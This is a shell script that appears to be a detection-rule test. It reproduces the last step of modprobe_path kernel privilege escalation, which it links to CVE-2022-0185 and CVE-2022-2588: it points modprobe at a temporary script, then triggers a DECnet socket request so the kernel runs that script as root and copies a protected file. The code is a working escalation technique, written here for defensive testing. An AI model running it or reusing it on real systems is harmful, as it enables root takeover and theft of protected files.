#!/bin/sh
# @file overwrite-the-path-of-modprobe.sh
# @brief The path of modprobe is written over in kernel memory, and the kernel is asked for a protocol that no module gives. It runs the script it finds there as root.
# @author Santiago Caicedo
#
# source: a write to kernel memory, at modprobe_path: the last step of CVE-2022-0185, CVE-2022-2588 and many others
# needs: cat mktemp rm chmod perl
# expect: alert
# rule: P5
# severity: critical

was=$(cat /proc/sys/kernel/modprobe)
d=$(mktemp -d) && trap 'echo "modprobe $was" > "$1"; rm -r "$d"' EXIT
cat > "$d/own" <<END
#!/bin/sh
cat "$2" > "$d/out"
END
chmod 755 "$d" "$d/own"
echo "modprobe $d/own" > "$1"
# 12 is DECnet, which the kernel had until 6.1. The call returns when the
# script has ended.
perl -e 'socket(my $s, 12, 1, 0)'
cat "$d/out"
